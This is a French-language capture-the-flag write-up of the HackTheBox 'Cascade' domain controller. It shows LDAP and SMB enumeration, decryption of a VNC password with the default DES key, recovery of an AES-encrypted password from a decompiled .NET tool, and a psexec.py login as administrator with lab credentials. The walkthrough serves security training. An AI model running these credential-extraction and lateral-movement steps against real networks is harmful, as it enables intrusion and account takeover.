Cascade is a medium difficulty Windows machine configured as a Domain Controller. LDAP anonymous binds are enabled, and enumeration yields the password for user `r.thompson`, which gives access to a `TightVNC` registry backup. The backup is decrypted to gain the password for `s.smith`. This user has access to a .NET executable, which after decompilation and source code analysis reveals the password for the `ArkSvc` account. This account belongs to the `AD Recycle Bin` group, and is able to view deleted Active Directory objects. One of the deleted user accounts is found to contain a hardcoded password, which can be reused to login as the primary domain administrator.

# Enumération

```powershell
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid: 
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-15 23:48:37Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cascade.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cascade.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
| http-methods: 
|_  Supported Methods: HEAD POST OPTIONS
|_http-title: Not Found
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  unknown
49165/tcp open  unknown
Service Info: Host: CASC-DC1; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-07-15T23:49:41
|_  start_date: 2026-07-15T23:39:37
| smb2-security-mode: 
|   210: 
|_    Message signing enabled and required
|_clock-skew: -6s

NSE: Script Post-scanning.
Initiating NSE at 00:51
Completed NSE at 00:51, 0.00s elapsed
Initiating NSE at 00:51
Completed NSE at 00:51, 0.00s elapsed
Initiating NSE at 00:51
Completed NSE at 00:51, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 508.87 seconds
           Raw packets sent: 327864 (14.426MB) | Rcvd: 244 (10.664KB)

```

```powershell
domain:cascade.local
FQDN: CASC-DC1.cascade.local #Obtenu avec enum4linux-ng -A $target
CA: 
```

Dans la sortie Nmap, nous pouvons remarqué qu’il s’agit d’un controleur de domain avec le nom CASC-DC1 pour le domaine cascade.local. 

## Ports Ouverts

```powershell
53 #est ouvert et héberge un service DNS
88 #accueille le service Kerberos.
135 #sont ouverts et hébergent  les services de partage  RPC
139 # Héberge le service NetBIOS
445 #Héberge le service SMB
389/3268/636/3269 #hébergent respectivement les services LDAP/S
5985 #héberge le service WinRM
```

Vu que c’est un DC, nous allons dans un premier temps énumérer les services ouverts. Mais rien d’interressant le s’y trouve

```powershell
nmap $target --script="vuln or default" -p 53,88,135,139,389,445,636,3268,3269,5985
```

### 53 | Transfert de zone

Vu qu’il y a un serveur dns qui tourne, énumérons les transfert de zone, peut être qu”on peut tomber sur quelques choses. 

```powershell
dig @$target AXFR cascade.local
```

![](images/image-287.png)

### 88 | Kerberos

Nous avons tout d’abord lister

En ciblant le service Kerberos, nous avons listé les users et avons tester l’asrep mais aucun compte n’est vulnérables. 

```bash
GetNPUsers cascade.local/ -dc-ip $target
```

![](images/image-288.png)

## Ldap

Dumpons les infos ldap. 

- Enumération ldap en anonyme pour voir  si on peut extraire des informations d’une session anonyme.
```powershell
ldapsearch -x -H ldap://10.10.10.182 -b "dc=cascade,dc=local"
```

Nous avons pu extraire beaucoup de chose. Alors ce qu’on peut faire, c’est de faire sortir une liste d’utilisateur du domaine. 

```powershell
ldapsearch -x -H ldap://$target -b "dc=cascade,dc=local" | grep 'userPrincipalName' | tr '@' ' ' | awk '{print $2}' > users.txt
echo "Administrator" >> users.txt
echo "krbtgt" >> users.txt
```

![](images/image-289.png)

à cette liste, nous ajoutons les compres Administrator et krbtgt et vérifions cela avec kerbrute

```powershell
kerbrute userenum --dc $target -d cascade.local users.txt
#Pour filter les usersname
kerbrute userenum --dc $target -d cascade.local users.txt | awk '/VALID USERNAME/ {split($NF,a,"@"); print a[1]}'
```

![](images/image-290.png)

Sur 17 users, 12 sont valides. Maintenant nos recherches vont se focaliser sur ces différents utilisateurs à partir de maintenant. 

Nous testons à nouveau du asrep sur ces users. Mais toujours aucune info interressante

```powershell
GetNPUsers.py -request -format hashcat -outputfile ASREProastables.txt -usersfile usersvalide.txt -dc-ip $target "cascade.local"/
```

![](images/image-291.png)

Malheureusement, aucun des comptes ne mentionne « NO PREAUTH » à côté de leur nom dans la sortie. Cela signifie qu’il n’y aura pas de victoires faciles au roast AS-REP.

La prochaine étape est à présent est d”énumérer les users et les infos les consernant toujours avec LDAP. 

Tous d’abord voyons comment filter nos users. 

```powershell
ldapsearch -x -H ldap://$target -b "dc=cascade,dc=local" | grep 'dn' | grep -i 'users'
```

![](images/image-292.png)

Cela montre que Il nous suffit d’ajouter « ou=Users,ou=UK » à notre requête initiale et cela affichera toutes les informations concernant chaque compte de domaine

```powershell
ldapsearch -x -H ldap://$target -b "ou=Users,ou=UK,dc=cascade,dc=local"
#Pour un sers spécifique comme annoncé dans l'info de la box
ldapsearch -x -H ldap://10.10.10.182 -b "ou=Users,ou=UK,dc=cascade,dc=local" | grep -A 50 -i "# Ryan Thompson"
```

![](images/image-293.png)

Il semble que la chaîne soit encodée en base64 et qu’il est indiqué « Mot de passe hérité », ce qui semble prometteur.

Décodons le avec 

```powershell
echo "clk0bjVldmE=" | base64 --decode
```

```powershell
r.thompson:rY4n5ev
```

En le validant avec  netexec, on voit qu’il est bien valide. Nous avons nos premier crédentials, 

![](images/image-294.png)

La première chose qu’on peut fatigué, c’est le lister les partages aux quels il peut avoir accès

![](images/image-295.png)

Nous avons vu deux partages aux quels on peut s’interreser. Audit$ et Data

On essaie de lister d’abord ce qui est dans le partage Audit$. Nous ne pouvons lister alors passons à Data. 

![](images/image-296.png)

![](images/image-297.png)

```powershell
smb: \> ls
  .                                   D        0  Mon Jan 27 04:27:34 2020
  ..                                  D        0  Mon Jan 27 04:27:34 2020
  Contractors                         D        0  Mon Jan 13 02:45:11 2020
  Finance                             D        0  Mon Jan 13 02:45:06 2020
  IT                                  D        0  Tue Jan 28 19:04:51 2020
  Production                          D        0  Mon Jan 13 02:45:18 2020
  Temps                               D        0  Mon Jan 13 02:45:15 2020

\Contractors
NT_STATUS_ACCESS_DENIED listing \Contractors\*

\Finance
NT_STATUS_ACCESS_DENIED listing \Finance\*

\IT
  .                                   D        0  Tue Jan 28 19:04:51 2020
  ..                                  D        0  Tue Jan 28 19:04:51 2020
  Email Archives                      D        0  Tue Jan 28 19:00:30 2020
  LogonAudit                          D        0  Tue Jan 28 19:04:40 2020
  Logs                                D        0  Wed Jan 29 01:53:04 2020
  Temp                                D        0  Tue Jan 28 23:06:59 2020

\Production
NT_STATUS_ACCESS_DENIED listing \Production\*

\Temps
NT_STATUS_ACCESS_DENIED listing \Temps\*

\IT\Email Archives
  .                                   D        0  Tue Jan 28 19:00:30 2020
  ..                                  D        0  Tue Jan 28 19:00:30 2020
  Meeting_Notes_June_2018.html       An     2522  Tue Jan 28 19:00:12 2020

\IT\LogonAudit
  .                                   D        0  Tue Jan 28 19:04:40 2020
  ..                                  D        0  Tue Jan 28 19:04:40 2020

\IT\Logs
  .                                   D        0  Wed Jan 29 01:53:04 2020
  ..                                  D        0  Wed Jan 29 01:53:04 2020
  Ark AD Recycle Bin                  D        0  Fri Jan 10 17:33:45 2020
  DCs                                 D        0  Wed Jan 29 01:56:00 2020

\IT\Temp
  .                                   D        0  Tue Jan 28 23:06:59 2020
  ..                                  D        0  Tue Jan 28 23:06:59 2020
  r.thompson                          D        0  Tue Jan 28 23:06:53 2020
  s.smith                             D        0  Tue Jan 28 21:00:01 2020

\IT\Logs\Ark AD Recycle Bin
  .                                   D        0  Fri Jan 10 17:33:45 2020
  ..                                  D        0  Fri Jan 10 17:33:45 2020
  ArkAdRecycleBin.log                 A     1303  Wed Jan 29 02:19:11 2020

\IT\Logs\DCs
  .                                   D        0  Wed Jan 29 01:56:00 2020
  ..                                  D        0  Wed Jan 29 01:56:00 2020
  dcdiag.log                          A     5967  Fri Jan 10 17:17:30 2020

\IT\Temp\r.thompson
  .                                   D        0  Tue Jan 28 23:06:53 2020
  ..                                  D        0  Tue Jan 28 23:06:53 2020

\IT\Temp\s.smith
  .                                   D        0  Tue Jan 28 21:00:01 2020
  ..                                  D        0  Tue Jan 28 21:00:01 2020
  VNC Install.reg                     A     2680  Tue Jan 28 20:27:44 2020
smb: \> 

```

Jetons un coup d’oeil à Meeting_Notes_June_2018.html. 

D’après ce qui a été recueilli, le fichier qui m’intéresse le plus est « VNC Install.reg » puisque VNC est un logiciel de télécommande. Aussi parce qu’il est dans le dossier **s.smith**.

![](images/image-298.png)

Un autre mot de passe codé ! Cette fois, c’est encodé en hexadécime, donc je l’ai décodé avec la commande suivante :

```powershell
echo "6bcf2a4b6e5aca0f" | xxd -r -p
```

![](images/image-299.png)

Ça fonctionne, mais le mot de passe semble chiffré. C’est parce que c’est un mot de passe VNC.

Cependant, il existe une astuce permettant de décoder le mot de passe VNC en utilisant la clé de chiffrement par défaut et une réplique open-ssl.

```powershell
echo -n "6bcf2a4b6e5aca0f" | xxd -r -p | openssl enc -des-cbc --nopad --nosalt -K e84ad660c4721ae0 -iv 0000000000000000 -d -provider legacy -provider default | hexdump -Cv
```

![](images/image-300.png)

à qui appartiens ce mot de passe? Vérifions le avec netexec

![](images/image-301.png)

Il s’agit donc de s.smith. 

![](images/image-302.png)

Avant de poursuivre, explorons tout les fichiers aux quels nous avons accès avec thompson.

![](images/image-303.png)

Très intéressant ! On peut voir un indice d’un compte TemporaireAdmin qui a été supprimé – mais le mot de passe était le même que celui du compte Administrateur réel.En gros, cela nous dit que découvrir le mot de passe du TemporaireAdmin me donnera accès à l’hôte en tant que compte Administrateur.

On continue... Le fichier suivant à vérifier est le « ArkAdRecycleBin.log »

![](images/image-304.png)

Ce dossier est aussi très intéressant. Il nous indique qu’un programme est utilisé pour supprimer les utilisateurs et qu’il fonctionne sous le nom de **compte ArkSvc**.De plus, il a été observé que le compte **ArkSvc** fait partie du groupe **AD Recycle Bin**, probablement nécessaire pour ce programme. De plus, le compte fait partie du **groupe RemoteAccess Management** et peut utiliser WinRM pour administrer le DC à distance… 


Nous avons vu précédemment que s.mith appartient au groupe Audit dans la sortie LDAP, donc essayons de voir s’il peut accéder au partage Audits

![](images/image-305.png)

Et oui il a accès. Explorons de près tout les fichiers et voyons si on peut triuver une informatrions cruciale. 

Vérifions le fichier Audit.db trouvé dans le partage. 

![](images/image-306.png)

Cela montre qu’il y a 3 tableaux : **DeletedUserAudit, Ldap, Misc. Et donc on peut avoir les infos de chacune. **

![](images/image-307.png)

![](images/image-308.png)

la **table DeletedUserAudit** contient les utilisateurs supprimés, ce qui inclut **TempAdmin**. et Le tableau **Ldap** contient une entrée utilisateur : **ArkSvc** et une chaîne base64, qui semble être le mot de passe de l’utilisateur. On le décode on le teste pour voir à qui cela appartient.

```powershell
echo "BQO5l5Kj9MdErXx6Q6AGOw==" | base64 --decode
```

![](images/image-309.png)

On tombe à nouveau sur un mot de passe chiffré. 

On continue par explorer le reste des fichiers. 

```powershell
strings CascAudit.exe 
```

On remarque des caractères commes Decrypt. 

### **Débogage CascCrypto.dll**

Avec dnspy, on essaie de comprendre le fonctionnement du code (le chiffrement et le déchiffrement de)

![](images/image-310.png)

1. Le programme prend le texte clair et la clé clé.
2. AES est utilisé pour encrypter la combinaison texte clair + touche (taille du bloc 128)
3. Il y a un IV statique : **1tdyCbY1Ix49842**
4. CBC est le mode AES utilisé pour chiffrer la chaîne
5. Le mot de passe chiffré complet est codé en base 64

À ce stade, j’ai la plupart des informations nécessaires pour rétroconcevoir ce mot de passe, ce qui inclut la chaîne base64 et la valeur statique de l’IV. Cependant, la dernière pièce de ce puzzle que je dois trouver est la valeur « clé »

### **Débogage CascAudit.exe**

Puisque la clé n’était pas présente dans la DLL, elle sera probablement trouvée dans l’exécutable.

Pour cette raison, j’ai décidé d’ouvrir **CascAudit.exe** dans **dnSpy** puis de revoir le code pour voir si je pouvais trouver la clé.

Et peu après avoir vérifié main(), la clé a été découverte à la ligne 31 : **c4scadek3y654321**

![](images/image-311.png)

Parfait ! Cela signifie que j’ai toutes les pièces nécessaires pour rétroconcevoir ce mot de passe. 

utilisons l’outil Cyberchef pour pourvoir trouver le mot de passe

![](images/image-312.png)

ET voilà on a: **ArkSvc : w3lc0meFr31nd**

L’objectif maintenant? restaurer TempAdmin

![](images/image-313.png)

Vérifions les users suprimés avec 

```powershell
Get-ADObject -filter 'isdeleted -eq $true -and name -ne "Deleted Objects"' -includeDeletedObjects -property *
```

Cette commande affichera des informations sur tous les objets supprimés ; cependant, il y a un objet en particulier sur lequel je veux des informations – TempAdmin.

Pour obtenir des informations spécifiques sur l’utilisateur TempAdmin, j’ai ajusté la commande comme suit :

```powershell
Get-ADObject -Filter 'samaccountname -eq "TempAdmin"' -IncludeDeletedObjects -properties *
```

![](images/image-314.png)

Et oui on tombe sur son mot de passe qui est cencé être celui de l’admin. Decondons le en base64.

```powershell
echo 'YmFDVDNyMWFOMDBkbGVz' | base64 --decode
```

![](images/image-315.png)

![](images/image-316.png)

On voit bien que le mot de passe appartient à l’admin. 

On se connecte au dc avec 

```powershell
psexec.py cascade.local/administrator:'baCT3r1aN00dles'@$target
```

![](images/image-317.png)

On peut aussi se connecter via winrnm

Et voilà notre flag root

### Résumé

Dans ce guide, nous allons pirater la machine Cascade de HackTheBox.

Pour commencer, nous découvrirons rapidement que nous pouvons extraire des informations de LDAP à l’aide d’une session anonyme. Lors de notre énumération LDAP, nous créerons une liste de tous les utilisateurs du système, déterminerons quels utilisateurs sont des « cibles élevées » en fonction de leur appartenance à des groupes, puis déverserons les informations sur chacune des cibles élevées.

En creusant dans l’une des cibles élevées, une chaîne intéressante est trouvée : « cascadeLegacyPwd », qui contient un mot de passe codé en base64.

Après avoir trouvé le mot de passe de notre premier utilisateur, nous commencerons la deuxième phase d’énumération – l’énumération authentifiée. Pendant cette phase, nous découvrirons que nous avons accès aux partages PME, ce que nous n’avions PAS lors de la tentative d’accéder au service avec une session anonyme.

À partir de l’énumération SMB, nous découvrirons BEAUCOUP d’informations que nous trouverons utiles dans les étapes ultérieures de la boîte. De plus, nous découvrirons un autre mot de passe codé dans un fichier VNC que nous devrons décoder et déchiffrer.

En utilisant les identifiants du deuxième utilisateur, nous constaterons que nous avons accès à un dossier de partage particulier auquel nous n’avons pas pu accéder en tant que premier utilisateur. Ce dossier de partage contient un exécutable interne intéressant utilisé pour l’audit.

En transférant cet exécutable sur une machine de laboratoire Windows et en examinant le code source, la méthode de chiffrement du mot de passe est découverte; et, avec un peu de rétro-ingénierie, un troisième mot de passe est trouvé!

À ce stade, toutes les énumérations précédentes feront un cercle complet, et nous verrons que cet utilisateur fait partie d’un groupe spécial qui lui permet de restaurer la suppression d’objets AD.

En recueillant des informations sur un objet supprimé spécifique, un autre « cascadeLegacyPwd » est trouvé. Après avoir décodé le mot de passe, nous verrons qu’il appartient à l’administrateur de domaine!